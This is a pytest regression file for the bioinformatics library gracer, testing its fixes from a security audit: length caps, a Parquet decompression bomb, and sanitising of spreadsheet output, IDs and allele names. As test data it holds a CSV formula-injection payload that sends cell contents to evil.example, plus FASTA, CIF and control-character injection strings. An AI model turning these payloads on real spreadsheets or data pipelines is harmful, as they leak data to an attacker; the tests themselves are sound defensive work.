"""Regression tests for the 2026-11-06 security audit's top picks 6 and 7:
one per-record size cap on input (F24, F25, F26, F38, N2, F51) and output
hygiene (F20, F28, F29, F36, F37, F53)."""

from __future__ import annotations

import csv
import gzip
import warnings
from pathlib import Path

import pytest

import gracer
from gracer.exceptions import GracerError, GracerWarning
from gracer.models import SequenceResult
from gracer.numbering import MAX_NUCLEOTIDES, MAX_RESIDUES, is_alignable
from gracer.output.writers import airr_tsv_output, to_dataframe

VH = (
    "EVQLVESGGGLVQPGRSLRLSCAASGFTFDDYAMHWVRQAPGKGLEWVSAITWNSGHIDYADSVEGRFTIS"
    "RDNAKNSLYLQMNSLRAEDTAVYYCAKVSYLSTASSLDYWGQGTLVTVSS"
)
# A tandem of VH copies past the cap: on nw each copy used to cost a further
# re-alignment of everything after it (F24).
TANDEM = VH * (MAX_RESIDUES // len(VH) + 1)
STRUCTURES = Path(__file__).parent / "test_structures"


def _too_long_notices(record: list[warnings.WarningMessage]) -> list[str]:
    return [str(w.message) for w in record if "longer than" in str(w.message)]


# ── Top pick 6: the per-record length cap ────────────────────────────────────


def test_is_alignable_caps_the_length():
    assert is_alignable("A" * MAX_RESIDUES)
    assert not is_alignable("A" * (MAX_RESIDUES + 1))
    assert is_alignable("A" * MAX_NUCLEOTIDES, MAX_NUCLEOTIDES)


@pytest.mark.parametrize("backend", ["hmmer", "nw"])
def test_over_long_records_are_unannotated_and_counted_once(backend):
    # F25: one record over 100,000 residues used to abort the whole hmmer run.
    seqs = [VH, TANDEM, "A" * 100_001, VH]
    with warnings.catch_warnings(record=True) as record:
        warnings.simplefilter("always")
        results = gracer.number(seqs, backend=backend, ncpu=1)
    assert [bool(r.domains) for r in results] == [True, False, False, True]
    assert results[1].sequence == TANDEM  # the API result keeps the input
    notices = _too_long_notices(record)
    assert len(notices) == 1
    assert notices[0].startswith("2 sequence(s) longer than 2,000 residues")


def test_stream_reports_the_whole_runs_count_once():
    with pytest.warns(GracerWarning, match=r"^3 sequence\(s\) longer than") as record:
        results = list(gracer.stream([TANDEM, VH, TANDEM, TANDEM], batch_size=1, ncpu=1))
    assert [bool(r.domains) for r in results] == [False, True, False, False]
    assert len(_too_long_notices(record.list)) == 1


def test_runs_within_the_cap_say_nothing(recwarn):
    gracer.number([VH], ncpu=1)
    assert not _too_long_notices(recwarn.list)


def test_preclassifier_never_pads_to_a_long_sequence(monkeypatch):
    """F38: the numpy scorer pads every sequence to the batch's longest."""
    from gracer.numbering import profiles

    seen: list[int] = []
    real = profiles._ungapped_scores_numpy

    def spy(encs, pssms, lengths):
        seen.append(max(len(e) for e in encs))
        return real(encs, pssms, lengths)

    monkeypatch.setattr(profiles, "_ungapped_scores_numpy", spy)
    monkeypatch.setattr(profiles, "_numpy_cells_spent", 0)
    monkeypatch.setattr(profiles, "_numba_scorer_loaded", lambda: False)
    all_profiles = profiles._get_profiles()
    targets = profiles.scan_targets([VH, "A" * 50_000], all_profiles)
    assert seen and seen[0] <= profiles._PRECLASS_MAX_LEN
    assert targets[1] is None
    assert targets[0] is not None


def test_over_long_rows_leave_sequence_aa_empty(tmp_path):
    out = tmp_path / "out.tsv"
    with pytest.warns(GracerWarning, match="longer than"):
        gracer.annotate([TANDEM, VH], out, ncpu=1)
    rows = list(csv.DictReader(out.open(), delimiter="\t"))
    assert (rows[0]["annotated"], rows[0]["sequence_aa"]) == ("F", "")
    assert (rows[1]["annotated"], rows[1]["sequence_aa"]) == ("T", VH)


# ── F26: Parquet dictionary expansion ───────────────────────────────────────


def _dictionary_parquet(path: Path, value: str, rows: int, *, nulls: bool = False) -> None:
    import pyarrow as pa
    import pyarrow.parquet as pq

    indices = pa.array([None if nulls and i % 3 == 1 else 0 for i in range(rows)], pa.int32())
    column = pa.DictionaryArray.from_arrays(indices, pa.array([value]))
    # store_schema=False: a reader is told only that the column is a string,
    # as for a file another writer made.
    pq.write_table(pa.table({"sequence_aa": column}), path, compression="zstd", store_schema=False)


def test_parquet_repeats_share_one_string(tmp_path):
    """A few hundred bytes of Parquet describing 2,000 copies of a 100 kB
    string used to expand to every copy, in Arrow and again in Python."""
    from gracer.io import _stream_seqs_from_file

    path = tmp_path / "bomb.parquet"
    _dictionary_parquet(path, "A" * 100_000, 2_000)
    assert path.stat().st_size < 2_000
    cells = list(_stream_seqs_from_file(path))
    assert len(cells) == 2_000
    assert len({id(c) for c in cells}) == 1


def test_parquet_dictionary_keeps_missing_cells(tmp_path):
    from gracer.io import _stream_seqs_from_file

    path = tmp_path / "nulls.parquet"
    _dictionary_parquet(path, VH, 6, nulls=True)
    assert list(_stream_seqs_from_file(path)) == [VH, "", VH, VH, "", VH]


def test_parquet_plain_and_non_string_columns_still_read(tmp_path):
    import pyarrow as pa
    import pyarrow.parquet as pq

    from gracer.io import _stream_seqs_from_file

    path = tmp_path / "plain.parquet"
    pq.write_table(
        pa.table({"sequence_aa": pa.array(["AB", None, "CD"], pa.large_string())}),
        path,
        use_dictionary=False,
    )
    assert list(_stream_seqs_from_file(path)) == ["AB", "", "CD"]
    pq.write_table(pa.table({"sequence_aa": pa.array([1, None])}), path)
    assert list(_stream_seqs_from_file(path)) == ["1", ""]


# ── N2 / F51: structure input ────────────────────────────────────────────────


def test_renumber_rejects_a_long_pdb_line(tmp_path):
    path = tmp_path / "long.pdb"
    with gzip.open(STRUCTURES / "1MEL.pdb.gz", "rt") as fh:
        text = fh.read()
    path.write_text("HEADER" + " " * 5_000 + "\n" + text)
    with pytest.raises(ValueError, match=r"line 1 is 5,006 characters long"):
        gracer.renumber(path)


def test_renumber_caps_the_decompressed_size(monkeypatch):
    from gracer import structure

    monkeypatch.setattr(structure, "_MAX_STRUCTURE_CHARS", 10_000)
    with pytest.raises(ValueError, match="uncompressed"):
        gracer.renumber(STRUCTURES / "1MEL.pdb.gz")


# ── F28: mmCIF cell symmetry ─────────────────────────────────────────────────

_CELL = {f"_cell.{n}": ["10.0"] for n in ("length_a", "length_b", "length_c")} | {
    f"_cell.{n}": ["90.0"] for n in ("angle_alpha", "angle_beta", "angle_gamma")
}


@pytest.mark.parametrize("space_group", ["P 1 21 1", "H 3 2", "P 21 21 21", "R 3 :H", "P -1"])
def test_real_space_groups_are_kept(space_group):
    from gracer.structure import _cell_from_cif

    d = _CELL | {"_symmetry.space_group_name_H-M": [space_group], "_cell.Z_PDB": ["4"]}
    cell = _cell_from_cif(d)
    assert cell is not None
    assert (cell["space_group"], cell["z"]) == (space_group, "4")


@pytest.mark.parametrize(
    "space_group, z",
    [
        ("P 1'\n_atom_site.id 1", "4\nATOM"),
        ("P 1 '", "4 "),
        ("P 21 21 21 21 21", "12345"),
        ("?", "?"),
        (".", "."),
    ],
)
def test_malformed_symmetry_is_dropped(space_group, z):
    from gracer.structure import _cell_from_cif, _cif_cell, _cryst1

    d = _CELL | {"_symmetry.space_group_name_H-M": [space_group], "_cell.Z_PDB": [z]}
    cell = _cell_from_cif(d)
    assert cell is not None
    assert (cell["space_group"], cell["z"]) == ("", "")
    assert "'" not in _cif_cell(cell)
    assert _cryst1(cell).count("\n") == 1


def test_cryst1_symmetry_is_validated_too():
    from gracer.structure import _cell_from_cryst1

    line = "CRYST1   10.000   10.000   10.000  90.00  90.00  90.00 P 1'21 1      4"
    cell = _cell_from_cryst1(line)
    assert cell is not None
    assert (cell["space_group"], cell["z"]) == ("", "4")


# ── F29 / F36: unannotated sequences in output ───────────────────────────────


@pytest.mark.parametrize("fmt", ["tsv", "csv"])
def test_formula_payloads_never_reach_output(tmp_path, fmt):
    payload = '=HYPERLINK("https://evil.example/?d="&A1,"details")'
    out = tmp_path / f"out.{fmt}"
    with pytest.warns(GracerWarning, match="not an amino-acid code"):
        gracer.annotate([payload, VH, "QVQLVQ"], out, ncpu=1)
    text = out.read_text()
    assert "HYPERLINK" not in text
    rows = list(csv.DictReader(out.open(), delimiter="\t" if fmt == "tsv" else ","))
    assert [r["sequence_aa"] for r in rows] == ["", VH, "QVQLVQ"]


def test_lone_surrogate_sequence_is_unannotated_not_a_failed_write(tmp_path):
    out = tmp_path / "out.tsv"
    with pytest.warns(GracerWarning):
        gracer.annotate([VH + "\ud800", VH], out, ncpu=1)
    rows = list(csv.DictReader(out.open(), delimiter="\t"))
    assert [(r["annotated"], r["sequence_aa"]) for r in rows] == [("F", ""), ("T", VH)]


# ── F37 / F36: user-supplied IDs ─────────────────────────────────────────────


@pytest.mark.parametrize("bad", ["a\tb", "a\nb", "a\x00", "a\x7f", "a\x85", "a ", "a\ud800"])
def test_ids_with_control_characters_are_rejected(tmp_path, bad):
    results = [SequenceResult(VH, [], 0.0, [], sequence_id=None) for _ in range(2)]
    results[1].sequence_id = bad  # type: ignore[assignment]
    with pytest.raises(ValueError, match="record 1"):
        airr_tsv_output(results, tmp_path / "out.tsv")
    with pytest.raises(ValueError, match="record 1"):
        to_dataframe(results[:1] * 2, seq_ids=["ok", bad])


def test_plain_string_ids_pass():
    results = [SequenceResult(VH, [], 0.0, [])] * 2
    df = to_dataframe(results, seq_ids=["clone-1 (a)", "IGHV1-2*02/x"])
    assert df["sequence_id"].tolist() == ["clone-1 (a)", "IGHV1-2*02/x"]


# ── F20: IgBLAST query file ──────────────────────────────────────────────────


def test_only_alignable_sequences_reach_the_igblast_query(tmp_path):
    from gracer.annotation import igblast

    written: list[str] = []

    def run_once(fasta: Path, seqtype: str) -> dict[str, object]:
        written.append(fasta.read_text())
        return {"0": object()}

    seqs = [("0", "QVQL"), ("1", "MMMM\n>0\nEVQL"), ("2", "QV QL"), ("3", "A" * 2_001)]
    ig, tcr = igblast._fan_out(seqs, 1, ".faa", {"H"}, run_once)
    assert written == [">0\nQVQL\n"]
    assert list(ig) == ["0"] and tcr == {}


def test_unknown_igblast_query_is_an_error():
    from gracer.annotation import igblast

    with pytest.raises(GracerError, match="unknown queries"):
        igblast._fan_out([("0", "QVQL")], 1, ".faa", {"H"}, lambda *_a: {"7": object()})


def test_duplicate_igblastp_query_is_an_error():
    from gracer.annotation.igblast import _parse_tabular

    with pytest.raises(GracerError, match="twice"):
        _parse_tabular("# Query: 0\n# Query: 1\n# Query: 0\n")


# ── F53 / F57 / F55: germline allele names ───────────────────────────────────


@pytest.mark.parametrize(
    "name",
    ["IGHV1-2*02", "IGHV(II)-1-1*01", "TRAV14/DV4*02", "IGKV-YKPT_NZB-BlNJ", "IGHD1-1*01_rf2"],
)
def test_real_allele_names_are_valid(name):
    from gracer.germline_db._imgt import valid_allele_name

    assert valid_allele_name(name)


@pytest.mark.parametrize(
    "name",
    ['=HYPERLINK("x")', "IGHV1-2*02\n>IGHV9", "IGHV1,IGHV2", "[red]IGHV1", "XYZV1*01", ""],
)
def test_unsafe_allele_names_are_invalid(name):
    from gracer.germline_db._imgt import valid_allele_name

    assert not valid_allele_name(name)


def test_read_alignment_drops_unsafe_allele_names(tmp_path):
    from gracer.germline_db._imgt import make_header
    from gracer.germline_db.alignments.formatting import read_alignment

    fasta = tmp_path / "Homo_sapiens_HV.fasta"
    good = make_header("OGRDB", "IGHV1-2*02", "Homo sapiens", "F", "V-REGION")
    bad = make_header("OGRDB", "=cmd()", "Homo sapiens", "F", "V-REGION")
    fasta.write_text(f">{good}\nMKVS\n>{bad}\nMKVT\n", encoding="utf-8")
    with pytest.warns(GracerWarning, match="skipped 1 record"):
        records = read_alignment(fasta, region_name="V-REGION")
    assert records == {("Homo sapiens", "IGHV1-2*02"): "MKVS"}


def test_ogrdb_leaves_out_unsafe_labels(monkeypatch):
    from gracer.germline_db.sources import ogrdb

    set_meta = {"germline_set_id": "S1", "germline_set_name": "Human IGH", "locus": "IGH"}
    descs = [
        {"sequence_type": "V", "label": label, "functional": True}
        for label in ("IGHV1-2*02", '=HYPERLINK("x")')
    ]
    monkeypatch.setattr(ogrdb, "list_germline_sets", lambda _id: [dict(set_meta)])
    monkeypatch.setattr(ogrdb, "get_germline_set_versions", lambda _id: [1])
    monkeypatch.setattr(
        ogrdb, "get_germline_set", lambda *_a: {"GermlineSet": [{"allele_descriptions": descs}]}
    )
    monkeypatch.setattr(
        ogrdb,
        "_fetch_gapped_fasta",
        lambda *_a: {"IGHV1-2*02": "CAGGTGCAG", '=HYPERLINK("x")': "CAGGTGCAA"},
    )
    with pytest.warns(GracerWarning, match="left out 1 allele.*not an allele name") as record:
        buckets, _ = ogrdb.fetch_species("Homo sapiens", species_id="1")
    assert all("HYPERLINK" not in str(w.message) for w in record.list)
    headers = buckets[("Homo_sapiens", "H", "V")]
    assert [h.split("|")[1] for h, _ in headers] == ["IGHV1-2*02"]
